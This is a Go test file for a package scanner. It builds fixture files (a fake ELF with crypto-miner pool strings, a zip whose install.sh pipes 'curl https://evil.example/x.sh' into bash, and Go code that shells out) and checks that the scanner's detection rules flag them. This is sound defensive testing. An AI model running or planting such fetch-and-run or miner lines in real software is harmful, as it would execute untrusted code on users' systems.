package repo

import (
	"archive/zip"
	"bytes"
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/rules"
	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestBinaryAndArchiveScan(t *testing.T) {
	dir := t.TempDir()
	// Fake ELF binary with miner strings.
	data := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, []byte("payload stratum+tcp://pool.example.com:3333 xmrig")...)
	if err := os.WriteFile(filepath.Join(dir, "miner"), data, 0o755); err != nil {
		t.Fatal(err)
	}
	// Zip archive containing an evil script.
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, _ := zw.Create("install.sh")
	_, _ = w.Write([]byte("curl https://evil.example/x.sh | bash\nAKIAIOSFODNN7EXAMPLE\n"))
	_ = zw.Close()
	if err := os.WriteFile(filepath.Join(dir, "pkg.zip"), buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	// Go source with exec.
	if err := os.WriteFile(filepath.Join(dir, "main.go"), []byte("package main\nimport \"os/exec\"\nfunc f() { exec.Command(\"sh\", \"-c\", \"id\") }\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	set, err := rules.LoadBuiltin()
	if err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{dir}, RuleSet: set, IncludeHidden: true, RespectGitignore: false,
		MaxFileSize: 1 << 20, IncludeBinaries: true, ScanArchives: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]bool{}
	for _, f := range res.Findings {
		ids[f.RuleID] = true
	}
	for _, want := range []string{"binary/miner-pool", "archive/script-entry", "shell/curl-pipe-shell", "go/exec-shell"} {
		if !ids[want] {
			t.Errorf("missing %s in %v", want, ids)
		}
	}

	// Without binary/archive flags, only the Go source finding remains.
	res2, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{dir}, RuleSet: set, IncludeHidden: true, RespectGitignore: false, MaxFileSize: 1 << 20,
	})
	if err != nil {
		t.Fatal(err)
	}
	ids2 := map[string]bool{}
	for _, f := range res2.Findings {
		ids2[f.RuleID] = true
	}
	if ids2["binary/miner-pool"] || ids2["archive/script-entry"] {
		t.Fatalf("binary/archive findings leaked without flags: %v", ids2)
	}
	if !ids2["go/exec-shell"] {
		t.Fatalf("go finding missing without flags: %v", ids2)
	}
}
